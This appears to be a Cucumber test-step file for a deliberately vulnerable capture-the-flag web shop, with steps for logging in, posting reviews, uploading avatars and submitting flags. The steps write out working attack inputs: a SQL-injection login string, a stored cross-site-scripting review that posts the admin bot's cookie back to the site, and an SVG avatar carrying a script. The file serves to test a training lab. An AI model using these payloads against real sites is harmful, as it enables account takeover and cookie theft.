const assert = require('node:assert/strict');
const path = require('path');
const { Given, When, Then } = require('@cucumber/cucumber');
const { flagIn } = require('../../test/helpers/client');
const { startBot } = require('../../bot/admin-bot');
const flag = require('../../config/flags');

// Gherkin strings cannot easily hold the temp folder of the flag file: {flag_dir} stands for it.
const expand = (s) => s.replace('{flag_dir}', path.dirname(process.env.SERVER_FLAG_FILE));

Given('I am a visitor', function () {});

Given('I am logged in as {string} with password {string}', async function (username, password) {
  assert.equal((await this.client.login(username, password)).status, 302);
});

Given('I am logged in as admin through the login injection', async function () {
  assert.equal((await this.client.login("admin' --", 'anything')).status, 302);
});

When('I log in with username {string} and password {string}', async function (username, password) {
  this.page = await this.client.login(username, password);
});

When('I log out', async function () {
  this.page = await this.client.post('/logout', {});
});

When('I search for {string}', async function (term) {
  this.page = await this.client.get(`/products?q=${encodeURIComponent(term)}`);
});

When('I open {string}', async function (url) {
  this.page = await this.client.get(url);
});

When('I ping {string}', async function (host) {
  this.page = await this.client.post('/admin/tools/ping', { host: expand(host) });
});

When('I register as {string} with the extra field {string} set to {string}', async function (username, field, value) {
  this.page = await this.client.post('/register', { username, email: `${username}@b.io`, password: 'secret1', [field]: value });
  assert.equal(this.page.status, 302);
});

When('I register as {string} with no extra field', async function (username) {
  this.page = await this.client.post('/register', { username, email: `${username}@b.io`, password: 'secret1' });
  assert.equal(this.page.status, 302);
});

When('I submit the flag {string} for challenge {int}', async function (value, id) {
  await this.client.post('/score-board', { challengeId: String(id), flag: value });
});

When('I submit the real flag of challenge {int}', async function (id) {
  await this.client.post('/score-board', { challengeId: String(id), flag: flag(id) });
});

Then('I am logged in as {string}', async function (username) {
  assert.equal(this.page.status, 302);
  this.page = await this.client.get('/profile');
  assert.match(this.page.text, new RegExp(`<td>${username}</td>`));
});

Then('the login is refused', function () {
  assert.equal(this.page.status, 401);
  assert.match(this.page.text, /Invalid username or password/);
});

Then('the page shows the flag of challenge {int}', function (id) {
  assert.ok(this.page.text.includes(flag(id)), `flag ${id} not found`);
});

Then('the page shows no flag', function () {
  assert.equal(flagIn(this.page.text), null);
});

Then('the page contains {string}', function (text) {
  assert.ok(this.page.text.includes(text), `"${text}" not found`);
});

Then('the page status is {int}', function (status) {
  assert.equal(this.page.status, status);
});

Then('the loyalty cookie holds the flag of challenge {int}', function (id) {
  assert.equal(decodeURIComponent(this.client.cookies.get('cm_loyalty') || ''), flag(id));
});

When('I post a review on product {int} that exfiltrates the admin cookie', async function (productId) {
  const payload = `<script>fetch('/products/${productId}/reviews',{method:'POST',`
    + "headers:{'Content-Type':'application/x-www-form-urlencoded'},"
    + "body:'rating=5&comment='+encodeURIComponent(document.cookie)})</script>";
  await this.client.post(`/products/${productId}/reviews`, { rating: '5', comment: payload });
});

When('I post the review {string} on product {int}', async function (comment, productId) {
  await this.client.post(`/products/${productId}/reviews`, { rating: '5', comment });
});

When('the admin bot reads the new reviews', async function () {
  const bot = startBot({ baseUrl: this.shop.url, intervalMs: 10000000 });
  await new Promise((r) => setTimeout(r, 300));
  await bot.tick();
  await new Promise((r) => setTimeout(r, 500));
  bot.stop();
});

Then('product {int} shows the flag of challenge {int}', async function (productId, id) {
  const page = (await this.client.get(`/products/${productId}`)).text;
  assert.ok(page.includes(flag(id)), `flag ${id} not found on product ${productId}`);
});

Then('product {int} shows {string}', async function (productId, text) {
  const page = (await this.client.get(`/products/${productId}`)).text;
  assert.ok(page.includes(text), `"${text}" not found on product ${productId}`);
});

Then('the scoreboard shows {string}', async function (text) {
  this.page = await this.client.get('/score-board');
  assert.ok(this.page.text.includes(text), `"${text}" not found`);
});

Then('product {int} does not show {string}', async function (productId, text) {
  const page = (await this.client.get(`/products/${productId}`)).text;
  assert.ok(!page.includes(text), `"${text}" found on product ${productId}`);
});

// Reset of the whole site. Scenarios share one shop, so the waiting time is lifted where it is not the subject.
async function withoutCooldown(config, action) {
  const cooldown = config.resetCooldownMs;
  config.resetCooldownMs = 0;
  try { await action(); } finally { config.resetCooldownMs = cooldown; }
}

Given('the shop was just reset', async function () {
  await withoutCooldown(this.shop.config, () => this.client.post('/score-board/reset', {}));
});

When('I reset the shop', async function () {
  this.page = await this.client.post('/score-board/reset', {});
  assert.equal(this.page.status, 302);
});

// Challenge 9 - Avatar Bomb
async function uploadAvatar(client, baseUrl, svg) {
  const fd = new FormData();
  fd.append('avatar', new Blob([svg], { type: 'image/svg+xml' }), 'avatar.svg');
  await fetch(`${baseUrl}/profile/avatar`, {
    method: 'POST', redirect: 'manual', headers: { Cookie: client.cookieHeader() }, body: fd,
  });
}

When('I upload an SVG avatar with a script', async function () {
  await uploadAvatar(this.client, this.shop.url, '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>');
  this.avatarUrl = (await this.client.get('/profile')).text.match(/\/uploads\/[A-Za-z0-9._-]+/)[0];
});

When('I upload a plain avatar', async function () {
  await uploadAvatar(this.client, this.shop.url, '<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"/></svg>');
});

Then('my avatar is served as an SVG with its script', async function () {
  const res = await fetch(`${this.shop.url}${this.avatarUrl}`);
  assert.match(res.headers.get('content-type'), /image\/svg\+xml/);
  assert.ok((await res.text()).includes('<script>'), 'the SVG script should be served intact');
});

Then('opening my avatar exposes the flag of challenge {int} in a cookie', async function (id) {
  const res = await fetch(`${this.shop.url}${this.avatarUrl}`);
  const cookie = res.headers.getSetCookie().find((x) => x.startsWith('cm_secret='));
  assert.ok(cookie, 'cm_secret cookie should be set');
  assert.equal(decodeURIComponent(cookie.split(';')[0].slice('cm_secret='.length)), flag(id));
});

Then('my profile shows an uploaded avatar', async function () {
  assert.match((await this.client.get('/profile')).text, /\/uploads\//);
});
